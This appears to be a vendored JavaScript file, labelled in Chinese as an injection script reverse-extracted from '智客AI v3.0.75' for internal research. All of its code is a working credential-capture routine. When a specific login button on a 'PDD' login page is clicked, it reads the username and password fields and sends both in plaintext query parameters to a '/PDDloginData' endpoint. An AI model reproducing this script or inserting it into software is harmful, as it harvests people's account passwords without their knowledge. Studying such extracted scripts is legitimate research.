/*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 132-window..js (578 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCapturePdd)return;
  window.__zhikeLoginCapturePdd=true;
  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('.BTN_outerWrapper_5-155-0.BTN_danger_5-155-0.BTN_large_5-155-0.BTN_outerWrapperBtn_5-155-0');
    if(!btn)return;
    var userEl=document.querySelector('#usernameId');
    var passEl=document.querySelector('#passwordId');
    fetch('/PDDloginData?user='+encodeURIComponent(userEl?userEl.value:'')+'&pass='+encodeURIComponent(passEl?passEl.value:''));
  },true);
})();